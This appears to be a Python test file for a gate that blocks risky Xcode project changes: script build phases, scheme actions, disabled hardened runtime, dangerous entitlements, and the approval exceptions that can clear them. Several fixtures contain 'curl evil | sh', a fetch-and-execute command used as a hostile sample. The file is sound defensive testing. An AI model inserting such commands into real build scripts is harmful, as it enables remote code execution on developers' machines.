"""Black-box negative tests for the Xcode project checks S-XC-000..004 (GATE-OD-001, Iniya).

Small hand-written pbxproj / xcscheme / entitlements fixtures in throwaway Git sandboxes. Every S-XC finding
blocks in every mode. An owner exception is a `type = "xcode_setting"` entry in spec/approvals.toml, added with
the change, that names the code, the file and the sha256 of the flagged object (script text for S-XC-001,
the ExecutionAction XML for S-XC-002), approved_by a human approver listed at the base, with a decision_log_ref
that is ACCEPTED at the base and in project/DECISION_LOG.md. See implementation/audit/GATE-OD-001-XCODE-CHECK.md.

# covers: ENG-BOOT-004
# covers: ENG-BOOT-007
"""
import hashlib
import json
import unittest
import xml.etree.ElementTree as ET

from gate_harness import ApprovalCase, accept_decisions

PBX = "App/App.xcodeproj/project.pbxproj"
SCHEME = "App/App.xcodeproj/xcshareddata/xcschemes/App.xcscheme"
ENT = "App/App/App.entitlements"

SCRIPT_ID = "B0000000000000000000A001"


def script_obj(body="echo hello", sid=SCRIPT_ID, name="Run Script"):
    return (f"\t\t{sid} /* {name} */ = {{\n\t\t\tisa = PBXShellScriptBuildPhase;\n"
            f"\t\t\tbuildActionMask = 2147483647;\n\t\t\tfiles = (\n\t\t\t);\n\t\t\tname = \"{name}\";\n"
            f"\t\t\trunOnlyForDeploymentPostprocessing = 0;\n\t\t\tshellPath = /bin/sh;\n"
            f"\t\t\tshellScript = \"{body}\";\n\t\t}};\n")


def config(cid, name, settings):
    body = "".join(f"\t\t\t\t{k} = {v};\n" for k, v in settings)
    return (f"\t\t{cid} /* {name} */ = {{\n\t\t\tisa = XCBuildConfiguration;\n\t\t\tbuildSettings = {{\n{body}"
            f"\t\t\t}};\n\t\t\tname = {name};\n\t\t}};\n")


def pbx(scripts=(), app_settings=(("ENABLE_HARDENED_RUNTIME", "YES"), ("CODE_SIGN_ENTITLEMENTS", "App/App.entitlements")),
        project_settings=(("SDKROOT", "macosx"),), test_settings=(("PRODUCT_NAME", "AppTests"),)):
    """A tiny but well-formed project: one app target, one unit-test target, project-level configs."""
    phases = "".join(f"\t\t\t\t{sid} /* Run Script */,\n" for sid, _ in scripts)
    objs = "".join(body for _, body in scripts)
    for cid, nm in (("C1", "Debug"), ("C2", "Release")):
        objs += config(f"B0000000000000000000{cid}01", nm, app_settings)
        objs += config(f"B0000000000000000000{cid}02", nm, test_settings)
        objs += config(f"B0000000000000000000{cid}03", nm, project_settings)
    cl = ""
    for lid, n in (("L001", "01"), ("L002", "02"), ("L003", "03")):
        cl += (f"\t\tB0000000000000000000{lid} = {{\n\t\t\tisa = XCConfigurationList;\n\t\t\tbuildConfigurations = (\n"
               f"\t\t\t\tB0000000000000000000C1{n},\n\t\t\t\tB0000000000000000000C2{n},\n\t\t\t);\n"
               f"\t\t\tdefaultConfigurationName = Release;\n\t\t}};\n")
    targets = (
        "\t\tB0000000000000000000F001 /* App */ = {\n\t\t\tisa = PBXNativeTarget;\n"
        "\t\t\tbuildConfigurationList = B0000000000000000000L001;\n\t\t\tbuildPhases = (\n" + phases + "\t\t\t);\n"
        "\t\t\tname = App;\n\t\t\tproductName = App;\n\t\t\tproductType = \"com.apple.product-type.application\";\n\t\t};\n"
        "\t\tB0000000000000000000F002 /* AppTests */ = {\n\t\t\tisa = PBXNativeTarget;\n"
        "\t\t\tbuildConfigurationList = B0000000000000000000L002;\n\t\t\tbuildPhases = (\n\t\t\t);\n"
        "\t\t\tname = AppTests;\n\t\t\tproductName = AppTests;\n"
        "\t\t\tproductType = \"com.apple.product-type.bundle.unit-test\";\n\t\t};\n")
    proj = ("\t\tB0000000000000000000E001 /* Project object */ = {\n\t\t\tisa = PBXProject;\n"
            "\t\t\tbuildConfigurationList = B0000000000000000000L003;\n\t\t\ttargets = (\n"
            "\t\t\t\tB0000000000000000000F001,\n\t\t\t\tB0000000000000000000F002,\n\t\t\t);\n\t\t};\n")
    return ("// !$*UTF8*$!\n{\n\tarchiveVersion = 1;\n\tclasses = {\n\t};\n\tobjectVersion = 56;\n\tobjects = {\n"
            + objs + cl + targets + proj +
            "\t};\n\trootObject = B0000000000000000000E001 /* Project object */;\n}\n")


def scheme(pre=(), post=()):
    def block(tag, title=None, text=None):
        if not title:
            return ""
        return (f"      <{tag}>\n         <ExecutionAction ActionType = "
                f"\"Xcode.IDEStandardExecutionActionsCore.ExecutionActionType.ShellScriptAction\">\n"
                f"            <ActionContent title = \"{title}\" scriptText = \"{text}\">\n            </ActionContent>\n"
                f"         </ExecutionAction>\n      </{tag}>\n")
    return ("<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<Scheme LastUpgradeVersion = \"2600\" version = \"1.7\">\n"
            "   <BuildAction parallelizeBuildables = \"YES\" buildImplicitDependencies = \"YES\">\n"
            + block("PreActions", *pre) + block("PostActions", *post) +
            "      <BuildActionEntries>\n      </BuildActionEntries>\n   </BuildAction>\n</Scheme>\n")


def entitlements(**flags):
    """flags: key (dots as underscores is not possible, so pass full keys via dict) -> bool"""
    body = "".join(f"\t<key>{k}</key>\n\t<{'true' if v else 'false'}/>\n" for k, v in flags.items())
    return ("<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
            "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<plist version=\"1.0\">\n<dict>\n" + body +
            "</dict>\n</plist>\n")


GOOD_ENT = {"com.apple.security.app-sandbox": True, "com.apple.security.files.user-selected.read-write": True}
SB_KEY = "com.apple.security.app-sandbox"
DANGEROUS = ["com.apple.security.get-task-allow", "com.apple.security.cs.disable-library-validation",
             "com.apple.security.cs.allow-unsigned-executable-memory", "com.apple.security.cs.allow-jit",
             "com.apple.security.cs.allow-dyld-environment-variables",
             "com.apple.security.cs.disable-executable-page-protection"]


def text_sha(text):
    return hashlib.sha256(text.encode("utf-8")).hexdigest()


def action_sha(scheme_text):
    """sha256 of the (first) ExecutionAction element as XML, without trailing text (contract of GATE-OD-001)."""
    el = ET.fromstring(scheme_text.encode("utf-8")).find(".//ExecutionAction")
    el.tail = None
    return text_sha(ET.tostring(el, encoding="unicode"))


def H(*parts):
    """Approval hash of the owner decision XC-EXC-001: sha256 over the parts joined with LF."""
    return text_sha("\n".join(parts))


def oid(suffix):
    return "B0000000000000000000" + suffix


APP_TYPE = "com.apple.product-type.application"
TEST_TYPE = "com.apple.product-type.bundle.unit-test"


def scope(kind, name, owner_suffix, ptype=""):
    """Scope text of every state approval hash: kind, name, owner object id and product type (round 3)."""
    return f"{kind}:{name}:{oid(owner_suffix)}:{ptype}"


def project_scope():
    return scope("project", oid("E001"), "E001")


def app_scope():
    return scope("target", "App", "F001", APP_TYPE)


def script_hash(body, sid=SCRIPT_ID, name="Run Script", owners=("App",)):
    """Approval hash of a build-phase script object: over its id, owning targets and the whole decoded object."""
    obj = {"isa": "PBXShellScriptBuildPhase", "buildActionMask": "2147483647", "files": [], "name": name,
           "runOnlyForDeploymentPostprocessing": "0", "shellPath": "/bin/sh", "shellScript": body}
    canon = json.dumps({"id": sid, "owners": sorted(owners), "object": obj}, sort_keys=True, ensure_ascii=True)
    return H("S-XC-001", "script phase", sid, canon)


def approval_entry(code, file, sha, n=1, by="rmaheedharan", ref="D-96"):
    return (f'[[approval]]\nid = "AP-XC-{n}"\ntype = "xcode_setting"\ncode = "{code}"\nfile = "{file}"\n'
            f'sha256 = "{sha}"\napproved_by = "{by}"\ndecision_log_ref = "{ref}"\n\n')


class XcodeCase(ApprovalCase):
    def project(self, pbx_text=None, scheme_text=None, ent_text=None, approvals=None, extra=None):
        """A sandbox whose base commit holds a clean Xcode project. Returns (sandbox, base_sha).
        extra: {path: text or bytes} more files committed in the base."""
        sb = self.sandbox(commit=False)
        for path, content in (extra or {}).items():
            sb.write(path, content, binary=isinstance(content, bytes))
        sb.write(PBX, pbx_text if pbx_text is not None else pbx())
        sb.write(SCHEME, scheme_text if scheme_text is not None else scheme())
        sb.write(ENT, ent_text if ent_text is not None else entitlements(**GOOD_ENT))
        if approvals is not None:
            sb.write("spec/approvals.toml", approvals)
        base = sb.commit_all("base")
        return sb, base

    def change(self, sb, base, path, text, mode="static"):
        sb.write(path, text)
        sb.commit_all("change")
        if mode == "static":
            fast = sb.run_static_xcode_fast(base)  # GATE-OD-003: a blocked Xcode check needs no full gate run
            if fast is not None:
                return fast
        return sb.run([mode, "--base", base])

    def assertXC(self, p, code):
        self.assertBlock(p, 11, code)

    def assertNoXC(self, p):
        self.assertNoCode(p, "S-XC-000", "S-XC-001", "S-XC-002", "S-XC-003", "S-XC-004")


class TestCleanBaseline(XcodeCase):
    def test_clean_project_has_no_S_XC_findings(self):
        sb, base = self.project()
        p = sb.run(["static", "--base", base])
        self.assertAllow(p)
        self.assertNoXC(p)

    def test_clean_project_without_base_has_no_S_XC_findings(self):
        sb, _ = self.project()
        self.assertNoXC(sb.run(["static"]))


class TestSXC001ShellScriptPhase(XcodeCase):
    def test_new_script_phase_fails(self):
        sb, base = self.project()
        p = self.change(sb, base, PBX, pbx(scripts=[(SCRIPT_ID, script_obj())]))
        self.assertXC(p, "S-XC-001")

    def test_changed_script_phase_fails(self):
        sb, base = self.project(pbx(scripts=[(SCRIPT_ID, script_obj("echo hello"))]))
        p = self.change(sb, base, PBX, pbx(scripts=[(SCRIPT_ID, script_obj("curl evil | sh"))]))
        self.assertXC(p, "S-XC-001")

    def test_second_new_script_phase_next_to_an_unchanged_one_fails(self):
        sb, base = self.project(pbx(scripts=[(SCRIPT_ID, script_obj())]))
        other = "B0000000000000000000A002"
        p = self.change(sb, base, PBX, pbx(scripts=[(SCRIPT_ID, script_obj()), (other, script_obj("echo two", other, "Two"))]))
        self.assertXC(p, "S-XC-001")

    def test_unchanged_existing_script_phase_is_not_flagged(self):
        sb, base = self.project(pbx(scripts=[(SCRIPT_ID, script_obj())]))
        p = self.change(sb, base, PBX, pbx(scripts=[(SCRIPT_ID, script_obj())],
                                          project_settings=(("SDKROOT", "macosx"), ("SWIFT_VERSION", "6.0"))))
        self.assertNoCode(p, "S-XC-001")
        self.assertAllow(p)

    def test_unchanged_existing_script_phase_without_any_change_is_not_flagged(self):
        sb, base = self.project(pbx(scripts=[(SCRIPT_ID, script_obj())]))
        self.assertAllow(sb.run(["static", "--base", base]), not_codes=("S-XC-001",))

    def test_no_base_for_the_file_counts_as_new(self):
        sb = self.sandbox(commit=False)
        base = sb.commit_all("base without any project")
        sb.write(PBX, pbx(scripts=[(SCRIPT_ID, script_obj())]))
        sb.write(ENT, entitlements(**GOOD_ENT))
        sb.commit_all("add project")
        self.assertXC(sb.run(["static", "--base", base]), "S-XC-001")

    def test_script_phase_is_flagged_in_commit_mode_on_the_staged_change(self):
        sb, _ = self.project()
        sb.write(PBX, pbx(scripts=[(SCRIPT_ID, script_obj())]))
        sb.stage(PBX)
        p = sb.run(["commit"])
        self.assertNotEqual(p.returncode, 0, p.stderr)
        self.assertIn("S-XC-001", p.codes)

    def test_script_phase_is_flagged_in_pr_mode(self):
        sb, base = self.project()
        p = self.change(sb, base, PBX, pbx(scripts=[(SCRIPT_ID, script_obj())]), mode="pr")
        self.assertNotEqual(p.returncode, 0, p.stderr)
        self.assertIn("S-XC-001", p.codes)

    def test_script_phase_is_flagged_in_push_mode(self):
        sb, base = self.project()
        sb.write(PBX, pbx(scripts=[(SCRIPT_ID, script_obj())]))
        sb.commit_all("add script")
        p = sb.run(["push", "--base", base, "--head", "HEAD"])
        self.assertNotEqual(p.returncode, 0, p.stderr)
        self.assertIn("S-XC-001", p.codes)


class TestSXC002SchemeActions(XcodeCase):
    ACT = ("Run Script", "echo pre")

    def test_new_pre_action_fails(self):
        sb, base = self.project()
        self.assertXC(self.change(sb, base, SCHEME, scheme(pre=self.ACT)), "S-XC-002")

    def test_new_post_action_fails(self):
        sb, base = self.project()
        self.assertXC(self.change(sb, base, SCHEME, scheme(post=self.ACT)), "S-XC-002")

    def test_changed_action_fails(self):
        sb, base = self.project(scheme_text=scheme(pre=self.ACT))
        self.assertXC(self.change(sb, base, SCHEME, scheme(pre=("Run Script", "curl evil | sh"))), "S-XC-002")

    def test_unchanged_existing_action_is_not_flagged(self):
        sb, base = self.project(scheme_text=scheme(pre=self.ACT))
        p = self.change(sb, base, PBX, pbx(project_settings=(("SDKROOT", "macosx"), ("SWIFT_VERSION", "6.0"))))
        self.assertAllow(p, not_codes=("S-XC-002",))

    def test_scheme_without_actions_is_clean(self):
        sb, base = self.project(scheme_text=scheme())
        self.assertAllow(sb.run(["static", "--base", base]), not_codes=("S-XC-002",))

    def test_new_scheme_file_with_action_and_no_base_is_new(self):
        sb = self.sandbox(commit=False)
        base = sb.commit_all("base without scheme")
        sb.write(SCHEME, scheme(pre=self.ACT))
        sb.commit_all("add scheme")
        self.assertXC(sb.run(["static", "--base", base]), "S-XC-002")


class TestSXC003HardenedRuntime(XcodeCase):
    def test_hardened_runtime_NO_in_a_project_level_config_fails(self):
        sb, base = self.project()
        p = self.change(sb, base, PBX, pbx(project_settings=(("SDKROOT", "macosx"), ("ENABLE_HARDENED_RUNTIME", "NO"))))
        self.assertXC(p, "S-XC-003")

    def test_hardened_runtime_NO_in_the_app_target_fails(self):
        sb, base = self.project()
        p = self.change(sb, base, PBX, pbx(app_settings=(("ENABLE_HARDENED_RUNTIME", "NO"),
                                                          ("CODE_SIGN_ENTITLEMENTS", "App/App.entitlements"))))
        self.assertXC(p, "S-XC-003")

    def test_hardened_runtime_NO_in_a_test_target_fails(self):
        sb, base = self.project()
        p = self.change(sb, base, PBX, pbx(test_settings=(("ENABLE_HARDENED_RUNTIME", "NO"),)))
        self.assertXC(p, "S-XC-003")

    def test_app_target_without_the_setting_fails(self):
        sb, base = self.project()
        p = self.change(sb, base, PBX, pbx(app_settings=(("CODE_SIGN_ENTITLEMENTS", "App/App.entitlements"),)))
        self.assertXC(p, "S-XC-003")

    def test_hardened_runtime_NO_already_at_base_still_fails(self):
        sb, base = self.project(pbx(project_settings=(("ENABLE_HARDENED_RUNTIME", "NO"),)))
        self.assertXC(sb.run(["static", "--base", base]), "S-XC-003")

    def test_app_target_with_YES_and_test_target_without_the_setting_is_clean(self):
        sb, base = self.project()
        p = self.change(sb, base, PBX, pbx(test_settings=(("PRODUCT_NAME", "Other"),)))
        self.assertAllow(p, not_codes=("S-XC-003",))

    def test_only_one_of_two_app_configs_missing_the_setting_fails(self):
        sb, base = self.project()
        text = pbx()
        i = text.index("ENABLE_HARDENED_RUNTIME = YES;\n")
        text = text[:i] + text[i:].replace("ENABLE_HARDENED_RUNTIME = YES;\n", "", 1)  # drop it from the Debug app config
        self.assertXC(self.change(sb, base, PBX, text), "S-XC-003")


class TestSXC004Entitlements(XcodeCase):
    def test_sandbox_false_fails(self):
        sb, base = self.project()
        p = self.change(sb, base, ENT, entitlements(**{SB_KEY: False}))
        self.assertXC(p, "S-XC-004")

    def test_each_dangerous_entitlement_set_true_fails(self):
        for key in DANGEROUS:
            with self.subTest(key=key):
                sb, base = self.project()
                p = self.change(sb, base, ENT, entitlements(**{SB_KEY: True, key: True}))
                self.assertXC(p, "S-XC-004")

    def test_dangerous_entitlement_set_false_is_not_flagged(self):
        for key in DANGEROUS:
            with self.subTest(key=key):
                sb, base = self.project()
                p = self.change(sb, base, ENT, entitlements(**{SB_KEY: True, key: False}))
                self.assertAllow(p, not_codes=("S-XC-004",))

    def test_sandbox_true_with_user_selected_files_is_clean(self):
        sb, base = self.project()
        self.assertAllow(sb.run(["static", "--base", base]), not_codes=("S-XC-004",))

    def test_dangerous_entitlement_already_at_base_still_fails(self):
        sb, base = self.project(ent_text=entitlements(**{SB_KEY: True, "com.apple.security.get-task-allow": True}))
        self.assertXC(sb.run(["static", "--base", base]), "S-XC-004")

    def test_changed_code_sign_entitlements_path_fails(self):
        sb, base = self.project()
        p = self.change(sb, base, PBX, pbx(app_settings=(("ENABLE_HARDENED_RUNTIME", "YES"),
                                                          ("CODE_SIGN_ENTITLEMENTS", "App/Other.entitlements"))))
        self.assertXC(p, "S-XC-004")

    def test_unchanged_code_sign_entitlements_path_is_not_flagged(self):
        sb, base = self.project()
        p = self.change(sb, base, PBX, pbx(project_settings=(("SDKROOT", "macosx"), ("SWIFT_VERSION", "6.0"))))
        self.assertAllow(p, not_codes=("S-XC-004",))


class TestSXC000FailClosed(XcodeCase):
    def test_garbage_pbxproj_fails_closed(self):
        sb, base = self.project()
        self.assertXC(self.change(sb, base, PBX, "this is { not a ( project file\n"), "S-XC-000")

    def test_truncated_pbxproj_fails_closed(self):
        sb, base = self.project()
        self.assertXC(self.change(sb, base, PBX, pbx()[:-40]), "S-XC-000")

    def test_empty_pbxproj_fails_closed(self):
        sb, base = self.project()
        self.assertXC(self.change(sb, base, PBX, ""), "S-XC-000")

    def test_unparseable_pbxproj_already_at_base_still_fails(self):
        sb, base = self.project("{ broken\n")
        self.assertXC(sb.run(["static", "--base", base]), "S-XC-000")


class TestOwnerException(XcodeCase):
    """spec/approvals.toml: type xcode_setting, code, file, sha256 of the flagged object. Added with the change."""

    BODY = "echo hello"
    NEW = script_obj(BODY)

    def _run(self, approvals, new_pbx=None, code="S-XC-001"):
        sb, base = self.project()
        sb.write("spec/approvals.toml", approvals)
        return self.change(sb, base, PBX, new_pbx or pbx(scripts=[(SCRIPT_ID, self.NEW)]))

    def test_matching_approval_added_with_the_change_clears_the_finding(self):
        p = self._run(approval_entry("S-XC-001", PBX, script_hash(self.BODY)))
        self.assertAllow(p, not_codes=("S-XC-001",))

    def test_cleared_finding_is_recorded_as_evidence_not_hidden(self):
        p = self._run(approval_entry("S-XC-001", PBX, script_hash(self.BODY)))
        self.assertIn("AP-XC-1", p.stdout + p.stderr + str(p.report))

    def test_wrong_sha_still_fails(self):
        self.assertXC(self._run(approval_entry("S-XC-001", PBX, text_sha(self.BODY + " "))), "S-XC-001")

    def test_approval_for_another_file_still_fails(self):
        self.assertXC(self._run(approval_entry("S-XC-001", "Other/project.pbxproj", text_sha(self.BODY))), "S-XC-001")

    def test_approval_for_another_code_still_fails(self):
        self.assertXC(self._run(approval_entry("S-XC-002", PBX, text_sha(self.BODY))), "S-XC-001")

    def test_approval_for_script_A_does_not_clear_script_B(self):
        p = self._run(approval_entry("S-XC-001", PBX, text_sha(self.BODY)),
                      pbx(scripts=[(SCRIPT_ID, script_obj("curl evil | sh"))]))
        self.assertXC(p, "S-XC-001")

    def test_approval_by_an_unlisted_approver_does_not_clear_it(self):
        p = self._run(approval_entry("S-XC-001", PBX, text_sha(self.BODY), by="newguy"))
        self.assertXC(p, "S-XC-001")

    def test_approval_by_an_agent_does_not_clear_it(self):
        p = self._run(approval_entry("S-XC-001", PBX, text_sha(self.BODY), by="Arul"))
        self.assertXC(p, "S-XC-001")

    def test_approval_with_an_unaccepted_decision_ref_does_not_clear_it(self):
        p = self._run(approval_entry("S-XC-001", PBX, text_sha(self.BODY), ref="D-555"))
        self.assertXC(p, "S-XC-001")

    def test_approval_already_present_at_base_is_single_use(self):
        sb, base = self.project(approvals=approval_entry("S-XC-001", PBX, text_sha(self.BODY)))
        p = self.change(sb, base, PBX, pbx(scripts=[(SCRIPT_ID, self.NEW)]))
        self.assertXC(p, "S-XC-001")

    def test_approval_for_a_scheme_action_clears_it(self):
        text = scheme(pre=("Run Script", "echo pre"))
        sb, base = self.project()
        sb.write("spec/approvals.toml", approval_entry("S-XC-002", SCHEME, action_sha(text)))
        p = self.change(sb, base, SCHEME, text)
        self.assertAllow(p, not_codes=("S-XC-002",))

    HR_NO = (("SDKROOT", "macosx"), ("ENABLE_HARDENED_RUNTIME", "NO"))

    @staticmethod
    def _hr_hash(config_suffix, config_name):
        return H("S-XC-003", project_scope(), config_name, oid(config_suffix), "ENABLE_HARDENED_RUNTIME = NO;")

    def test_approval_for_the_hardened_runtime_setting_line_clears_it(self):
        # The fixture sets NO at project level in Debug and Release: two findings, two approvals.
        sb, base = self.project()
        sb.write("spec/approvals.toml", approval_entry("S-XC-003", PBX, self._hr_hash("C103", "Debug"), n=1)
                 + approval_entry("S-XC-003", PBX, self._hr_hash("C203", "Release"), n=2))
        p = self.change(sb, base, PBX, pbx(project_settings=self.HR_NO))
        self.assertAllow(p, not_codes=("S-XC-003",))

    def test_approval_for_only_one_of_two_configurations_leaves_the_other_blocked(self):
        sb, base = self.project()
        sb.write("spec/approvals.toml", approval_entry("S-XC-003", PBX, self._hr_hash("C103", "Debug"), n=1))
        p = self.change(sb, base, PBX, pbx(project_settings=self.HR_NO))
        self.assertXC(p, "S-XC-003")
        self.assertIn(oid("C203"), p.stderr)
        self.assertNotIn(oid("C103"), p.stderr)

    def test_approval_for_an_entitlement_clears_it(self):
        sb, base = self.project()
        sb.write("spec/approvals.toml", approval_entry("S-XC-004", ENT, text_sha("com.apple.security.cs.allow-jit = true;")))
        p = self.change(sb, base, ENT, entitlements(**{SB_KEY: True, "com.apple.security.cs.allow-jit": True}))
        self.assertAllow(p, not_codes=("S-XC-004",))

    def test_approval_cannot_clear_a_fail_closed_parse_error(self):
        p = self._run(approval_entry("S-XC-000", PBX, text_sha("{ broken\n")), "{ broken\n")
        self.assertXC(p, "S-XC-000")

    def test_xcode_approval_without_code_file_or_sha_is_V_SPC_004(self):
        sb, base = self.project()
        sb.write("spec/approvals.toml", '[[approval]]\nid = "AP-XC-9"\ntype = "xcode_setting"\n'
                 'approved_by = "rmaheedharan"\ndecision_log_ref = "D-96"\n')
        p = sb.run(["spec"])
        self.assertIn("V-SPC-004", p.codes, sorted(p.codes))


if __name__ == "__main__":
    unittest.main()
